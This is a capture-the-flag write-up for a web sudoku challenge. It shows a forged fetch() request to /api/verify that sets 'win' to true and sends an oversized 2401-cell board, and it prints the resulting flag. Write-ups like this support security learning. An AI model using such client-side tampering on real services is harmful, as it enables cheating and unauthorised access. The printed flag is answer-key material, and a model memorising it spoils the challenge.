# i love sudoku | baby

*i really love playing sudoku but this one sudoku i bumped into is definitely broken, i need to win ts in order to get the flag, can u do it????????*

**Attachment:** `dist.zip` & http://103.185.52.198:47125/
**Author:** eve

**Solution:**

When I opened the web challenge, there is a sudoku game. When I inspected the source, the game sends a JSON request to `/api/verify`. The payload is built on the client:

```js
const payload = {
    win: false,
    template: Math.floor(Math.random() * 5),
    board: boardData
};
```

I can exploit this by sending the request myself, changing `win: false` to `win: true`, and making the board contain 2401 cells.

I opened Developer Tools, went to the Console, and sent this payload:

```js
fetch('/api/verify', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    win: true,
    template: 0,
    board: Array(2401).fill(0)
  })
}).then(r => r.json()).then(console.log)
```

The server responded with the flag:

![](../assets/regen_b4ac08c498.png)

**Flag:** `PETIR{i_love_sudoku_tapi_minesweeper_seru_juga_si_pengen_ngoding_minesweeper_co-op}`
